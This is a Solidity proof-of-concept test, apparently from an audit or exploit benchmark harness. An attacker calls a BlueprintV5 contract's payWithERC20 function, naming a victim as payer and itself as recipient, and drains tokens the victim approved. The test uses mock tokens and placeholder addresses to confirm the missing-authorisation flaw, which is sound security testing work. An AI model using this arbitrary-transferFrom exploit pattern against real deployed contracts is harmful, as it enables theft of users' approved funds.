// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim funds and approves BlueprintV5 for normal protocol payment use.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // 1) Fee-wallet recipient variant succeeds.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 10e18, victim, feeWallet);
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + 10e18, "fee wallet variant failed");

        // 2) Arbitrary attacker recipient variant also succeeds.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + 100e18, "attacker did not receive drained funds");
        assertEq(mockToken.balanceOf(victim), victimBefore - 110e18, "victim not drained");
    }
}
